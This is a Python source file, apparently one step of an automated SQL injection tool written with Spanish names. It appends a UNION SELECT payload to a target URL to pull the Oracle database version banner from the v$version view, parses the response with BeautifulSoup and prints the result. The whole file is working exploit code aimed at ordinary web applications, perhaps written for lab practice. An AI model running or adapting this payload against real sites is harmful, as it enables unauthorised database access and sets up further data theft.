from Interfaces.EstrategiaDeEnrutamiento import EstrategiaDeEnrutamiento
from Services.Peticiones import Peticiones
from bs4 import BeautifulSoup
from urllib.error import HTTPError
import re

class EstrategiaExplotacionVulnerabilidad(EstrategiaDeEnrutamiento):
    def __init__(self,peticiones:Peticiones):
        self.__peticiones= peticiones
        super().__init__()
    def __explotacionvulnerabilidad(self):
        try:
            url_con_payload_extraccion_base_datos=self._datos.url_explotar+"union select banner,null from v$version -- -"
            respuesta = self.__peticiones.enviarpeticion(url_con_payload_extraccion_base_datos)
            if respuesta.status_code == 200:
                respuesta_parseada=BeautifulSoup(respuesta.text,"html.parser")
                version_base_datos = respuesta_parseada.find(string=re.compile(r"Oracle Database",re.IGNORECASE))
                self._datos.poner_nombre_version_de_la_base_de_datos(version_base_datos)
                print(f"5.-Version de la base de datos extraida:\n {self._datos.version_de_la_base_de_datos}")
        except HTTPError as e:
            print(f"Ocurrio un error al explotar la vulnerabilidad \n Error:{e}")

    def correr(self):
        self.__explotacionvulnerabilidad()
